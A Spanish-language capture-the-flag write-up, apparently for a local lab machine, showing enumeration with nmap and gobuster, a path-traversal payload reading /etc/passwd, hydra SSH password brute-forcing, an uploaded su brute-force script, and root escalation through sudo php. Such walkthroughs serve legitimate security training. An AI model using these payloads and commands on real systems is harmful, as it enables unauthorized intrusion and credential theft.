<img width="518" alt="image" src="https://github.com/user-attachments/assets/044ad623-1183-41a8-a793-ee0f57bfe886">


Empezamos realizando un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**


<img width="470" alt="image" src="https://github.com/user-attachments/assets/99725431-b7dc-43f1-809f-35ecd93410c5">


Tras ver el puerto 80 abierto, realizo un **gobuster dir -u 172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -x php,txt,py,html,zip,md** descubriendo un directorio interensate.


<img width="355" alt="image" src="https://github.com/user-attachments/assets/c00bbe19-67c7-4b94-aef1-7910576798e5">


Ya que cuando accedemos directamente encontramos la página de configuración de apache


<img width="647" alt="image" src="https://github.com/user-attachments/assets/fe0e609f-45e2-4e12-a71e-1834066150fb">


Tras entrar en el directorio **/shop** vemos lo siguiente


<img width="720" alt="image" src="https://github.com/user-attachments/assets/d953bb25-321c-4666-aeaf-fdc0aca3349b">


En esta última web, vemos un mensaje adicional, a simple vista parece un fallo de programación pero podemos deducir que existe alguna llamada tipo **get** que espera un **archivo**


<img width="184" alt="image" src="https://github.com/user-attachments/assets/7d562e6b-396c-421a-8777-afe24e38cd58">

así que, vuelvo a realizar un **gobuster dir -u 172.17.0.2/shop/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -x php,txt,py,html,zip,md** , donde vemos que cuando accedemos a la **http://172.17.0.2/shop**, realmente estamos accediendo a **http://172.17.0.2/shop/index.php**


<img width="283" alt="image" src="https://github.com/user-attachments/assets/483baaa7-b00f-4a49-a9e7-d12384a4c578">


Entonces al ver el **get** de antes, deduzco que existe un **Local File Inlcusion**, aprovechando esta vulnerabilidad, pongo lo siguiente en la url
**http://172.17.0.2/shop/index.php?archivo=../../../../../../etc/passwd**


<img width="701" alt="image" src="https://github.com/user-attachments/assets/e2adc120-42ef-4d37-8d7e-613d7bbf4f5e">


Como ya tengo los usuario, ahora puedo aprovechar para hacer una fuerza bruta. **hydra -l manchi -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2**
como vemos ya tenemos un usuario así que entraremos por **SSH**

<img width="470" alt="image" src="https://github.com/user-attachments/assets/0ae44956-975f-4318-9530-1ce2df61a4fb">


<img width="447" alt="image" src="https://github.com/user-attachments/assets/9a66ce19-b787-4a0c-99a7-b8898d290f3b">


Tras revisar la máquina victima, no encuentro indicios de escalada de privilegios posible, así que deberemos de enviar un script a la máquina para poder hacer esta operativa. tras comprobar que no funciona **Wget** ni **Curl**, solo nos queda hacerlo por el comando **SCP** (secure copy) para este cometido, primero, descargaremos de github el **Linux-Su-Force** https://github.com/Maalfer/Sudo_BruteForce, una vez descargado, nos situamos dentro de la carpeta y realizamos lo siguiente **scp Linux-Su-Force.sh manchi@172.17.0.2:/home/manchi** con esto enviaremos el script, ahora haremos lo mismo con el disccionario **rockyou.txt**, **scp /usr/share/wordlists/rockyou.txt manchi@172.17.0.2:/home/manchi**


<img width="470" alt="image" src="https://github.com/user-attachments/assets/c9dd0cc9-a5f2-49d8-afc4-7ac4fece791e">


Ahora le daremos permisos **chmod +x Linux-Su_force.sh**


<img width="218" alt="image" src="https://github.com/user-attachments/assets/b20aa3a9-80c4-4132-9096-762fe81db97e">


ahora lo usaremos de la siguiente manera **./Linux-Su-Force.sh seller rockyou.txt**


<img width="256" alt="image" src="https://github.com/user-attachments/assets/40aa875e-1237-4e90-90c6-54bf7ec2008c">


Ahora nos logeamos como **seller**, **su seller**, y realizamos un **sudo -l**


<img width="482" alt="image" src="https://github.com/user-attachments/assets/5d48db0d-81dd-4624-be1c-45605409fff1">


Para escalar privilegios a **root** procederemos de la siguiente manera.**CMD="/bin/bash"** , **sudo -u root /usr/bin/php -r "system('$CMD');"**



<img width="188" alt="image" src="https://github.com/user-attachments/assets/d5755be3-2ff4-4839-8d99-1bfbb9449b94">


Una vez ejecutados los comandos como se indica en la web de GTFOBINS, ya somos **root**


<img width="354" alt="image" src="https://github.com/user-attachments/assets/291c67d3-3464-4b93-953f-abfe27a8861e">























